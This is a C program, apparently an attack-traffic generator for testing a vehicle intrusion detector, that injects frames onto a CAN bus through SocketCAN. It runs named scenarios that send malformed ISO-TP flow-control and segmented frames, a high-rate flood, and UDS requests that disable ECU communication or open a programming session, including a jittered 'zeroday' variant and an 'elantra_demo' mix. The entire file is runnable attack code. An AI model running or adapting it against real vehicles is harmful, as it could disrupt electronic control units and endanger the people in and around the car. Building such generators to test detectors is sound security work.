#define _DEFAULT_SOURCE
#define _POSIX_C_SOURCE 200809L

#include "isotp_common.h"

#include <errno.h>
#include <linux/can.h>
#include <linux/can/raw.h>
#include <net/if.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <time.h>
#include <unistd.h>

static volatile sig_atomic_t g_running = 1;

static void handle_signal(int sig) {
    (void)sig;
    g_running = 0;
}

static void sleep_us(long us) {
    if (us <= 0) {
        return;
    }
    struct timespec ts;
    ts.tv_sec = us / 1000000L;
    ts.tv_nsec = (us % 1000000L) * 1000L;
    while (nanosleep(&ts, &ts) == -1 && errno == EINTR) {
        if (!g_running) {
            break;
        }
    }
}

static uint32_t xorshift32(uint32_t *state) {
    uint32_t x = *state;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    *state = x;
    return x;
}

static int open_can_socket(const char *ifname) {
    int sock = socket(PF_CAN, SOCK_RAW, CAN_RAW);
    if (sock < 0) {
        perror("socket(PF_CAN)");
        return -1;
    }

    struct ifreq ifr;
    memset(&ifr, 0, sizeof(ifr));
    snprintf(ifr.ifr_name, sizeof(ifr.ifr_name), "%s", ifname);
    if (ioctl(sock, SIOCGIFINDEX, &ifr) < 0) {
        perror("ioctl(SIOCGIFINDEX)");
        close(sock);
        return -1;
    }

    struct sockaddr_can addr;
    memset(&addr, 0, sizeof(addr));
    addr.can_family = AF_CAN;
    addr.can_ifindex = ifr.ifr_ifindex;

    if (bind(sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("bind(AF_CAN)");
        close(sock);
        return -1;
    }

    return sock;
}

static int send_frame(int sock, uint32_t can_id, const uint8_t data[8]) {
    struct can_frame frame;
    memset(&frame, 0, sizeof(frame));
    frame.can_id = can_id;
    frame.can_dlc = 8;
    memcpy(frame.data, data, 8);
    ssize_t n = write(sock, &frame, sizeof(frame));
    return (n == (ssize_t)sizeof(frame)) ? 0 : -1;
}

int main(int argc, char **argv) {
    const char *scenario = NULL;
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--scenario") == 0 && i + 1 < argc) {
            scenario = argv[++i];
        } else {
            fprintf(stderr, "Usage: %s --scenario <a1..a8|a9_zeroday|elantra_demo>\n", argv[0]);
            return 1;
        }
    }

    if (!scenario) {
        fprintf(stderr, "Missing --scenario\n");
        return 1;
    }

    signal(SIGINT, handle_signal);
    signal(SIGTERM, handle_signal);

    int sock = open_can_socket(CAN_IFACE);
    if (sock < 0) {
        return 1;
    }

    printf("[ATTACKER] Running scenario '%s' on %s\n", scenario, CAN_IFACE);
    fflush(stdout);

    uint32_t rng = (uint32_t)time(NULL) ^ 0xA5A55A5AU;
    if (rng == 0) {
        rng = 0x12345678U;
    }
    unsigned int step = 0;

    while (g_running) {
        if (strcmp(scenario, "a1") == 0) {
            uint8_t d[8] = {0x30U, 0x01U, 0x7FU, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U};
            send_frame(sock, REQ_CAN_ID, d);
            sleep_us(40000);
        } else if (strcmp(scenario, "a2") == 0) {
            uint8_t d[8] = {0x31U, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U};
            send_frame(sock, REQ_CAN_ID, d);
            sleep_us(40000);
        } else if (strcmp(scenario, "a3") == 0) {
            uint8_t d[8] = {0x32U, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U};
            send_frame(sock, REQ_CAN_ID, d);
            sleep_us(40000);
        } else if (strcmp(scenario, "a4") == 0) {
            uint8_t d[8] = {0x1FU, 0xFFU, 0x22U, 0xF1U, 0x90U, 0x00U, 0x00U, 0x00U};
            send_frame(sock, REQ_CAN_ID, d);
            sleep_us(60000);
        } else if (strcmp(scenario, "a5") == 0) {
            if ((step % 2U) == 0U) {
                uint8_t ff[8] = {0x10U, 0x14U, 0x2EU, 0xF1U, 0x99U, 0x01U, 0x02U, 0x03U};
                send_frame(sock, REQ_CAN_ID, ff);
                sleep_us(10000);
            }
            uint8_t cf[8] = {0x25U, 0xDEU, 0xADU, 0xBEU, 0xEFU, 0xCAU, 0xFEU, 0xBAU};
            send_frame(sock, REQ_CAN_ID, cf);
            sleep_us(50000);
        } else if (strcmp(scenario, "a6") == 0) {
            uint8_t d[8] = {0x03U, 0x22U, 0xF1U, 0x90U, 0x00U, 0x00U, 0x00U, 0x00U};
            send_frame(sock, REQ_CAN_ID, d);
            sleep_us(25000);
        } else if (strcmp(scenario, "a7") == 0) {
            uint8_t d[8] = {0x3FU, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U};
            send_frame(sock, REQ_CAN_ID, d);
            sleep_us(40000);
        } else if (strcmp(scenario, "a8") == 0) {
            uint8_t d[8] = {0x00U, 0xAAU, 0x55U, (uint8_t)(step & 0xFFU), 0x11U, 0x22U, 0x33U, 0x44U};
            send_frame(sock, FLOOD_CAN_ID, d);
            sleep_us(500);
        } else if (strcmp(scenario, "a9_zeroday") == 0) {
            uint8_t d[8];
            uint32_t r1 = xorshift32(&rng);
            uint32_t r2 = xorshift32(&rng);
            if ((step % 2U) == 0U) {
                /* 03 28 03 01 <high-entropy padding> */
                d[0] = 0x03U;
                d[1] = 0x28U;
                d[2] = 0x03U;
                d[3] = 0x01U;
                d[4] = (uint8_t)((r1 >> 0) & 0xFFU);
                d[5] = (uint8_t)((r1 >> 8) & 0xFFU);
                d[6] = (uint8_t)((r1 >> 16) & 0xFFU);
                d[7] = (uint8_t)((r1 >> 24) & 0xFFU);
            } else {
                /* 02 10 02 <high-entropy padding> */
                d[0] = 0x02U;
                d[1] = 0x10U;
                d[2] = 0x02U;
                d[3] = (uint8_t)((r1 >> 0) & 0xFFU);
                d[4] = (uint8_t)((r2 >> 0) & 0xFFU);
                d[5] = (uint8_t)((r2 >> 8) & 0xFFU);
                d[6] = (uint8_t)((r2 >> 16) & 0xFFU);
                d[7] = (uint8_t)((r2 >> 24) & 0xFFU);
            }
            send_frame(sock, REQ_CAN_ID, d);
            /* Irregular burst intervals: 15ms - 45ms jitter */
            long jitter_us = 15000L + (long)(xorshift32(&rng) % 30001U);
            sleep_us(jitter_us);
        } else if (strcmp(scenario, "elantra_demo") == 0) {
            uint32_t phase = step % 4U;
            if (phase == 0U) {
                uint8_t d[8] = {0x1FU, 0xFFU, 0x22U, 0xF1U, 0x90U, 0x00U, 0x00U, 0x00U};
                send_frame(sock, REQ_CAN_ID, d);
            } else if (phase == 1U) {
                uint8_t d[8] = {0x25U, 0xDEU, 0xADU, 0xBEU, 0xEFU, 0xCAU, 0xFEU, 0xBAU};
                send_frame(sock, REQ_CAN_ID, d);
            } else if (phase == 2U) {
                uint8_t d[8] = {0x30U, 0x01U, 0x7FU, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U};
                send_frame(sock, REQ_CAN_ID, d);
            } else {
                uint8_t d[8] = {0x32U, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U, 0x00U};
                send_frame(sock, REQ_CAN_ID, d);
            }
            sleep_us(50000);
        } else {
            fprintf(stderr, "Unknown scenario: %s\n", scenario);
            close(sock);
            return 1;
        }
        step++;
    }

    close(sock);
    return 0;
}
